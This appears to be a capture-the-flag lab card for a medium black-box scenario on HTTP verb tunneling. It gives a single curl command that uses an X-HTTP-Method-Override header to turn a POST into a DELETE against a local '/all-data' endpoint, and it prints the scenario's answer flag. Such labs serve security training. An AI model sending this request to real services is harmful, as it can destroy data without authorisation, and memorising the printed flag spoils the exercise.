# Scenario 183 — HTTP verb tunneling via X-HTTP-Method-Override

**Port:** 8183 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** HVO

`curl -X POST -H 'X-HTTP-Method-Override: DELETE' http://localhost:8183/all-data`.

## Flag
`FLAG{edb387e2fef6539c303285ae736bf1a4}`
